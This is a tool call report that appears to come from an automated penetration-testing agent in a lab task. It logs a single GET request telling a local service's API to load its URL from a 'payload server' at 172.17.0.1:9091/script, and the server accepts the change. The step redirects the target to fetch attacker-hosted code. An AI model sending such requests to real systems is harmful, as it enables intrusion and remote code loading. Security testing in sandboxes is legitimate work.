# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: set_url_to_host_payload_server
- **Call ID**: 3KtgvZSXvGk1i5lPfqZ9AyCS9BJ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: url=http://172.17.0.1:9091/script
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32871/api/set
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32871/api/set)
[info] request packet (221 bytes):
GET /api/set?url=http%3A%2F%2F172.17.0.1%3A9091%2Fscript HTTP/1.1
Host: 127.0.0.1:32871
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32871 is open
[info] dns: 191ns, connect: 210.258µs, server: 1.249757ms, total: 2.319014ms
[info] response: HTTP/1.1 200 OK (body size: 45)
[info] response packet [size:193] saved to /home/djx/yakit-projects/temp/http-response-667858402.txt
[info] response packet (193 bytes):
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Mon, 14 Dec 2026 04:01:49 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 45

API URL set to: http://172.17.0.1:9091/script
``````````

## STDERR

(empty)
